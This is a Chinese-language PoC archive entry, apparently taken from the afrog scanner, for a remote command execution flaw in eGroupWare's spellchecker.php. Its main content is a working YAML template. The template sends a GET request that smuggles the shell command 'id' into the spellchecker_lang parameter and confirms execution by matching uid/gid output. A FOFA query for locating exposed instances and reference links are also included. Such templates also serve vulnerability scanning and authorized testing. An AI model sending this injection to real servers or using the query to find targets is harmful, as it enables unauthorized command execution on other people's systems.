---
title: 'egroupware-rce: eGroupWare spellchecker.php 远程命令执行'
cve: ''
severity: 高危
type: ''
vendor: ''
product: egroupware
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/egroupware-rce.yaml
biupoc_url: https://poc.biu.life/ti/yVV_3mnT_ebwKTd0OZjUJ4KXs9A4nqERzQbx7mEET0EQU9SnTD4V-MQ1tcoDkUIEW1qGK61SVWDiECJvvdAB3ROtXNXhRQpBPTey9_O7Y0_divAC
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/eGroupWare-spellchecker.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/78693.html
- https://www.exploit-db.com/exploits/48720
- https://www.tenable.com/plugins/nessus/45023
- https://www.tenablecloud.cn/plugins/nessus/45023
- https://github.com/advisories/GHSA-5gx6-f2qq-475f
- https://cve.imfht.com/detail/CVE-2010-3313
- https://github.com/novanazizr/eGroupWare-1.14-RCE
- https://www.exploit-db.com/exploits/11777
---

# egroupware-rce: eGroupWare spellchecker.php 远程命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yVV_3mnT_ebwKTd0OZjUJ4KXs9A4nqERzQbx7mEET0EQU9SnTD4V-MQ1tcoDkUIEW1qGK61SVWDiECJvvdAB3ROtXNXhRQpBPTey9_O7Y0_divAC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：egroupware
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

eGroupWare是一个多用户，在以PHP为基础的API上的定制集为基础开发的，以WEB为基础的工作件套装，其中 spellchecker.php 文件中存在命令执行漏洞fofa: app="EGROUPWARE-产品"

## PoC

```yaml
id: egroupware-rce

info:
  name: eGroupWare spellchecker.php 远程命令执行
  author: zan8in
  severity: critical
  description: |-
    eGroupWare是一个多用户，在以PHP为基础的API上的定制集为基础开发的，以WEB为基础的工作件套装，其中 spellchecker.php 文件中存在命令执行漏洞
    fofa: app="EGROUPWARE-产品"
  tags: egroupware,rce
  created: 2024/02/28

rules:
  r0:
    request:
      method: GET
      path: /egroupware/phpgwapi/js/fckeditor/editor/dialog/fck_spellerpages/spellerpages/server-scripts/spellchecker.php?spellchecker_lang=egroupware_spellchecker_cmd_exec.nasl%7C%7Cid%7C%7C
    expression: |
      response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_egroupware-rce-egroupware-spellchecker-php-远程命令执行.yaml`](../../pocs/2025/2025_egroupware-rce-egroupware-spellchecker-php-远程命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/egroupware-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/eGroupWare-spellchecker.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/78693.html
- https://www.exploit-db.com/exploits/48720
- https://www.tenable.com/plugins/nessus/45023
- https://www.tenablecloud.cn/plugins/nessus/45023
- https://github.com/advisories/GHSA-5gx6-f2qq-475f
- https://cve.imfht.com/detail/CVE-2010-3313
- https://github.com/novanazizr/eGroupWare-1.14-RCE
- https://www.exploit-db.com/exploits/11777
